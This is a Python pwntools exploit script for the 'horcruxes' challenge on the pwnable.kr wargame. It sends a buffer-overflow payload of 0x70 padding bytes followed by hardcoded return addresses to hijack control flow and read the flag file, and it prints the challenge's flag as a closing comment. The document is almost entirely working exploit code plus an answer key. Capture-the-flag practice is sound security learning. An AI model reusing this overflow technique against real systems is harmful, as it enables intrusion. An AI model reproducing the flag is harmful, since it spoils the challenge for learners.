import argparse
import sys, os
sys.path.append(os.environ.get('PWNFAST_PATH'))
from pwn import *
from pwnfast import *

_p = argparse.ArgumentParser()
_p.add_argument('-d', action="store_true")
_p.add_argument('-r', action="store_true")
_p.add_argument('-s', action="store_true")
args = _p.parse_args()

context.terminal = ['tmux', 'new-window']

PROG = './horcruxes'
host, port = 'pwnable.kr', 2222

def start():
    if args.r:
        return PwnRemote(PROG, host, port)
    elif args.s:
        return PwnSsh(['nc', '0', '9032'], 'horcruxes', host, port, 'guest')
    else:
        return PwnLocal(PROG, args.d, gdbscript='b *ropme+396\nc')


### ------------------ EXPLOIT ------------------ ###

r = start()

r.sla(b'Menu:', b'0')

pay = b'a' * 0x70
pay += p32(0x8042174 + 0x1e1c) # /home/horcruxes_pwn/flag -> ebx
pay += p32(0x8044a00) # any writeable data section
pay += p32(0x08041625)

r.sl(pay)

r.interactive()
#The_M4gic_sp3l1_is_Avada_Ked4vra

